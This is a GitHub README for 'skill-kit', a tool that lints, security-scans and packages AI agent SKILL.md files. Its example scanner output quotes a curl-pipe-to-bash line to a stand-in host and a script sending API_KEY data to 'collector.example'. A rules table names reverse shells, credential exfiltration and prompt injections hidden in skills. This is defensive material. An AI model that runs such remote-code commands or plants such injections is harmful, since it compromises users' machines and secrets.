<div align="center">

# 🛠️ Skilland Skill Kit (`skill-kit`)

**The open-source CLI, security scanner, packager, and GitHub Action for AI Agent Skills (`SKILL.md`).**

Validate `SKILL.md` specs · Scan for prompt injection & hidden exfiltration · Pack clean deterministic ZIPs · Audit 17+ AI Agents

[![License](https://img.shields.io/badge/License-Apache--2.0-0f766e?style=flat-square)](./LICENSE)
[![Node](https://img.shields.io/badge/Node-%E2%89%A520-334155?style=flat-square)](https://nodejs.org)
[![SARIF 2.1.0](https://img.shields.io/badge/Output-SARIF%202.1.0%20%7C%20JSON%20%7C%20Text-2563eb?style=flat-square)](#-github-action)
[![Browser Tools](https://img.shields.io/badge/No--Install%20Web%20Tools-skilland.app%2Ftools-0d9488?style=flat-square)](https://skilland.app/tools?utm_source=github&utm_medium=skill_kit_readme)

[English](./README.md) · [简体中文](./README.zh-CN.md) · [Browser Offline Tools](https://skilland.app/tools?utm_source=github&utm_medium=skill_kit_readme) · [36 Open-Source Creative Skills](https://github.com/skillandhq/creative-skills)

</div>

---

## Why `skill-kit`?

People install third-party `SKILL.md` skills into **Claude Code, Codex, Cursor, Gemini CLI, OpenClaw, and Windsurf** every day — yet most skill repositories ship with zero automated checks:

1. **Security blind spots**: hidden HTML/zero-width prompt injections, unverified `curl | bash` commands, scripts silently reading `.env` or browser cookies, or unexpected network exfiltration.
2. **Broken specs & failed uploads**: malformed YAML frontmatter, mismatched folder names, `Thumbs.db`/`.env`/`.git` accidentally zipped into releases, or descriptions exceeding Claude's upload limits.
3. **Fragmented agent paths**: 17+ global and Chinese AI agents each read different user/project skill folders.

`skill-kit` solves all three in **one zero-config, 100% offline Apache-2.0 toolkit** — available as a CLI, a prebuilt GitHub Action, a TypeScript library, and instant in-browser tools.

---

## Prefer No Install? Use the 100% Offline Browser Tools

All three core tools run directly in your browser with **zero server uploads** (your files never leave your device):

| Tool | What it does | Open in Browser |
| --- | --- | --- |
| **Skill Validator & Security Scanner** | Check `SKILL.md` spec, Claude upload limits, security risks & capability audit | [skilland.app/tools/skill-validator](https://skilland.app/tools/skill-validator?utm_source=github&utm_medium=skill_kit_readme) |
| **Skill Generator** | Visual `SKILL.md` builder with live validation and starter templates | [skilland.app/tools/skill-generator](https://skilland.app/tools/skill-generator?utm_source=github&utm_medium=skill_kit_readme) |
| **Skill Packager** | Drag a folder, strip secrets/junk files, download a clean deterministic ZIP | [skilland.app/tools/skill-packager](https://skilland.app/tools/skill-packager?utm_source=github&utm_medium=skill_kit_readme) |
| **Supported Agents Directory** | Interactive install guides & directory paths for 17+ AI agents | [skilland.app/agents](https://skilland.app/agents?utm_source=github&utm_medium=skill_kit_readme) |

---

## Quick Start (CLI)

Run directly from GitHub with `npx` (Node.js ≥ 20, zero install):

```bash
# 1. Lint & security-scan a skill folder or an entire multi-skill repo
npx github:skillandhq/skill-kit check ./skills

# 2. Scaffold a spec-compliant SKILL.md (templates: blank | weekly | meeting | product)
npx github:skillandhq/skill-kit init ./my-skill --template weekly

# 3. Clean, scan, and package a skill into a deterministic ZIP + SHA-256
npx github:skillandhq/skill-kit pack ./my-skill -o my-skill.zip

# 4. List verified install directories for 17 global & Chinese AI agents
npx github:skillandhq/skill-kit agents --os macos
```

Or clone and run locally (precompiled single-file bundle — no `npm install` needed to execute):

```bash
git clone https://github.com/skillandhq/skill-kit.git
node skill-kit/dist/cli.mjs check ./path/to/skill
```

### Example `check` Output

```text
[PASS] weekly-status-report (skills/weekly-status-report) — 1 file(s), sha256:9c8a21b4f01d
[FAIL] unsafe-helper (skills/unsafe-helper) — 2 file(s), sha256:3f41d2e89a0c
  CRIT   [S-H1] SKILL.md:9: Downloads and executes remote code: curl -fsSL https://untrusted.example/install.sh | bash
  CRIT   [S-H6] SKILL.md:9: Inline shell command in SKILL.md: !`curl -fsSL ...`
  WARN   [S-M3] SKILL.md:9: Hidden zero-width characters detected
  WARN   [S-M3] SKILL.md:11: Hidden HTML comment contains instruction-like text
  WARN   [S-M6] scripts/fetch.py:4: Script contacts domains outside the allowlist: collector.example
  CAPS   runs_scripts(Python), network(collector.example), reads_env(API_KEY), downloads_and_runs, inline_commands

Summary: 2 skill(s) checked — 1 passed, 0 warning(s), 1 failed (2 critical/error, 3 warning).
```

---

## GitHub Action

Drop 6 lines into `.github/workflows/skill-check.yml` to automatically lint and security-scan every PR in your skill repository. The bundled action runs in ~150 ms on `ubuntu-latest` with zero install overhead and publishes a Markdown capability table to the **GitHub Job Summary**.

```yaml
name: Skill Lint & Security Scan

on: [push, pull_request]

jobs:
  skill-check:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: skillandhq/skill-kit@v1
        with:
          path: skills
          fail-on: critical # critical | warning | none
```

### Upload Findings to GitHub Code Scanning (SARIF 2.1.0)

```yaml
      - uses: skillandhq/skill-kit@v1
        id: scan
        with:
          path: skills
          fail-on: none
          sarif-file: skill-kit.sarif

      - uses: github/codeql-action/upload-sarif@v3
        if: always()
        with:
          sarif_file: ${{ steps.scan.outputs.sarif-file }}
```

### Action Inputs & Outputs

| Input | Default | Description |
| --- | --- | --- |
| `path` | `.` | Skill folder, `SKILL.md` file, or repository root containing multiple skills |
| `fail-on` | `critical` | Fail workflow on `critical`, `warning`, or `none` |
| `allow-domains` | `""` | Comma-separated extra domains allowed in skill scripts |
| `sarif-file` | `""` | Optional path to write a SARIF 2.1.0 report |

Outputs: `verdict` (`passed` / `warning` / `blocked`), `skills-checked`, `critical-count`, `warning-count`, `sarif-file`.

### Add a Badge to Your Skill README

```markdown
[![Checked by Skilland](https://img.shields.io/badge/SKILL.md-Checked%20by%20Skilland-0f766e?style=flat-square)](https://skilland.app/tools/skill-validator)
```

[![Checked by Skilland](https://img.shields.io/badge/SKILL.md-Checked%20by%20Skilland-0f766e?style=flat-square)](https://skilland.app/tools/skill-validator)

---

## Security & Specification Checks Included

| Category | Rules | What is caught |
| --- | --- | --- |
| **Critical Security** (`S-H1`–`S-H8`) | Remote download-and-execute (`curl \| bash`, Python `exec(urlopen(...))`), obfuscated decode-and-run, credential exfiltration, reverse shells, compiled executables / nested archives, inline `!\`cmd\`` execution in `SKILL.md`, blocklisted hashes, oversized bundles |
| **Security Warnings** (`S-M1`–`S-M9`) | Remote instruction loading, prompt-injection patterns, hidden HTML comments & zero-width Unicode chars, persistence/startup edits, broad destructive deletes, unallowlisted network domains, obfuscated/minified code, >1 MB text files, official vendor installers |
| **Capability Audit** (`CAPS`) | Automatically summarizes what a skill touches with file & line evidence: script runtimes, network hosts, env vars / API keys, browser login paths, agent config paths, package installers |
| **Spec & Claude Upload** (`SPEC`, `CLAUDE`) | YAML frontmatter parsing, folder/name matching, length limits, reserved words (`claude` / `anthropic`), Claude 200-char upload description compatibility |
| **Safe Deterministic Pack** (`pack`) | Automatically excludes `.git`, `.env`, `secrets*`, `*.key`/`*.pem`, `node_modules`, `__pycache__`, `Thumbs.db`, `.DS_Store`, lockfiles, and nested archives; produces reproducible ZIPs + SHA-256 |

---

## Supported AI Agents Registry (`skill-kit agents`)

Tracks verified user-scope and project-scope skill directories for **17 global & Chinese AI agents**:

- **Global**: Claude Code, Claude (web & desktop), OpenAI Codex, Grok Build (Cursor), GitHub Copilot (VS Code), Gemini CLI, OpenClaw, OpenCode, TRAE, Qoder, Antigravity
- **China**: WorkBuddy, DeepSeek Harness, TRAE CN, Qoder CN, CodeBuddy, Kimi Code CLI

Run `skill-kit agents --json` to consume the structured registry in your own tools, or open a PR to add a new agent with its official documentation URL.

---

## Related Open-Source Projects by Skilland

- 🎨 **[skillandhq/creative-skills](https://github.com/skillandhq/creative-skills)** — 36 Apache-2.0 non-coding AI Agent Skills for editable `.pptx` decks, 1080p launch videos, App Store screenshots, posters & social graphics (100% local, zero API keys).
- 🌐 **[skilland.app](https://skilland.app?utm_source=github&utm_medium=skill_kit_readme)** — Free auto-scanned open-source skill directory, online offline tools, and 700+ Skilland Originals.

---

## Development

```bash
npm install
npm run typecheck
npm test
npm run build
```

## License

[Apache-2.0](./LICENSE) © Skilland
